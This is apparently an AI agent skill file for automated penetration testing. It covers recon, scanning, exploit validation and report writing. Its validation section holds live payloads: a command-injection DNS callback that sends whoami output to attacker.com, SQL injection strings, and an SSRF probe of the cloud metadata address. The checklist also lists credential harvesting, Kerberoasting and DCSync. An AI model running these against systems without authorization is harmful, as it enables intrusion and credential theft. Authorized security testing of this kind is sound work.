---
name: vapt-security-assessment
description: >
  Comprehensive Vulnerability Assessment and Penetration Testing (VAPT) skill
  for automated security assessments. Use when Claude needs to perform security
  testing, vulnerability scanning, exploitation validation, or generate security
  findings reports. Core principle: ZERO FALSE POSITIVES - every vulnerability
  must be validated before reporting.
---

# VAPT Security Assessment Skill

This skill enables comprehensive vulnerability assessment and penetration testing with automated validation to ensure zero false positives.

## Core Principle: Zero False Positives

**CRITICAL**: Never report a vulnerability without validation. Every finding must include:
1. Proof of exploitability (PoC command/script)
2. Evidence of successful exploitation (output/screenshot description)
3. Reproducible validation steps

## Assessment Methodology

### Phase 1: Reconnaissance & Enumeration

Execute enumeration systematically:

```bash
# Network Discovery
nmap -sn $TARGET_RANGE -oG - | grep "Up" | cut -d " " -f 2

# Service Enumeration
nmap -sV -sC -p- --min-rate=1000 $TARGET -oN nmap_full.txt

# Web Application Discovery
httpx -l targets.txt -ports 80,443,8080,8443 -title -status-code -o web_targets.txt
```

For Active Directory environments:
```bash
# Domain Enumeration
netexec smb $DC_IP -u '' -p '' --shares
rpcdump.py $DC_IP | grep -i "ms-rpc"

# User Enumeration
kerbrute userenum -d $DOMAIN users.txt --dc $DC_IP
```

### Phase 2: Vulnerability Scanning

Run automated scanners with validation focus:

```bash
# Nuclei Scanning (preferred for validation)
nuclei -l web_targets.txt -t cves/ -t vulnerabilities/ -severity critical,high -o nuclei_findings.txt

# Nessus/OpenVAS Export Analysis
# Parse and prioritize by exploitability, not just CVSS
```

### Phase 3: Validation & Exploitation

**MANDATORY**: Validate every finding before documentation.

#### Validation Script Pattern

For each vulnerability type, use `scripts/validate_*.py`:

```python
# Example validation flow
def validate_vulnerability(target, vuln_type, payload):
    """
    Returns:
        - validated: bool
        - evidence: str (output proving exploitation)
        - poc_command: str (reproducible command)
    """
    result = execute_exploit(target, payload)
    if is_successful(result):
        return True, result.output, generate_poc(target, payload)
    return False, None, None
```

#### Common Validation Patterns

**RCE Validation**:
```bash
# Time-based validation
curl -s "$URL" --data "cmd=sleep 5" -w "%{time_total}"

# DNS callback validation
curl -s "$URL" --data "cmd=nslookup $(whoami).attacker.com"
```

**SQLi Validation**:
```bash
# Boolean-based
curl -s "$URL?id=1' AND '1'='1" vs "$URL?id=1' AND '1'='2"

# Time-based
curl -s "$URL?id=1' AND SLEEP(5)--" -w "%{time_total}"
```

**SSRF Validation**:
```bash
# Internal service access
curl -s "$URL?fetch=http://169.254.169.254/latest/meta-data/"
```

### Phase 4: Documentation

Use structured format for all findings. See `references/finding_template.md` for complete template.

**Required Fields**:
- Finding Title
- Severity (Critical/High/Medium/Low/Info)
- CVSS Score
- Affected Asset(s)
- Description
- **Proof of Concept** (REQUIRED - exact commands)
- **Validation Evidence** (REQUIRED - output/results)
- Remediation
- References

## Available Scripts

- `scripts/validate_rce.py` - Remote code execution validation
- `scripts/validate_sqli.py` - SQL injection validation  
- `scripts/validate_ssrf.py` - Server-side request forgery validation
- `scripts/validate_auth.py` - Authentication bypass validation
- `scripts/enumerate_ad.py` - Active Directory enumeration
- `scripts/generate_report.py` - Findings report generation

## Validation Decision Tree

```
Finding Detected
    │
    ▼
Can it be exploited? ──No──► Discard (not a valid finding)
    │
   Yes
    │
    ▼
Document PoC commands
    │
    ▼
Execute and capture evidence
    │
    ▼
Is output consistent? ──No──► Re-test or Discard
    │
   Yes
    │
    ▼
Document as VALIDATED finding
```

## Severity Classification

| Severity | Criteria |
|----------|----------|
| Critical | RCE, Auth Bypass, Data Breach possible |
| High | SQLi, SSRF to internal, Privilege Escalation |
| Medium | XSS (stored), Information Disclosure (sensitive) |
| Low | XSS (reflected), Minor info disclosure |
| Info | Best practice violations, no direct impact |

## Integration Notes

This skill integrates with the CISO AI platform for:
- Automated scan orchestration
- Finding aggregation and deduplication
- Report generation with validation evidence
- Continuous monitoring workflows

## References

- `references/finding_template.md` - Standard finding documentation format
- `references/common_payloads.md` - Validated exploitation payloads
- `references/remediation_guide.md` - Standard remediation recommendations

---

## VAPT Assessment Checklist

### Phase 1: Reconnaissance
- [ ] **Network Discovery**
  - [ ] Live host identification
  - [ ] Port scanning (TCP/UDP)
  - [ ] Service version detection
  - [ ] OS fingerprinting
- [ ] **Web Discovery**
  - [ ] Subdomain enumeration
  - [ ] Virtual host discovery
  - [ ] Technology fingerprinting
  - [ ] Directory brute-forcing

### Phase 2: Vulnerability Scanning
- [ ] **Automated Scanning**
  - [ ] Nuclei (CVEs + vulns)
  - [ ] Nessus/OpenVAS
  - [ ] Nikto (web servers)
- [ ] **Manual Testing**
  - [ ] Input validation
  - [ ] Authentication testing
  - [ ] Authorization testing

### Phase 3: Exploitation & Validation
- [ ] **Injection Attacks**
  - [ ] SQL Injection (validate with scripts/validate_sqli.py)
  - [ ] Command Injection (validate with scripts/validate_rce.py)
  - [ ] LDAP/XPath Injection
- [ ] **Server-Side Attacks**
  - [ ] SSRF (validate with scripts/validate_ssrf.py)
  - [ ] XXE
  - [ ] SSTI
- [ ] **Client-Side Attacks**
  - [ ] Reflected XSS
  - [ ] Stored XSS
  - [ ] DOM XSS
  - [ ] CSRF
- [ ] **Authentication**
  - [ ] Brute force protection
  - [ ] Password policy
  - [ ] Session management
  - [ ] JWT vulnerabilities
- [ ] **Authorization**
  - [ ] IDOR/BOLA
  - [ ] Privilege escalation
  - [ ] Function-level access control

### Phase 4: Post-Exploitation
- [ ] **Lateral Movement**
  - [ ] Credential harvesting
  - [ ] Pivoting paths
- [ ] **Active Directory**
  - [ ] Domain enumeration
  - [ ] Kerberoasting
  - [ ] AS-REP roasting
  - [ ] DCSync

### Phase 5: Documentation
- [ ] **For Each Finding**
  - [ ] Severity + CVSS
  - [ ] PoC command (REQUIRED)
  - [ ] Evidence (REQUIRED)
  - [ ] Remediation
- [ ] **Report**
  - [ ] Executive summary
  - [ ] Technical findings
  - [ ] Remediation roadmap

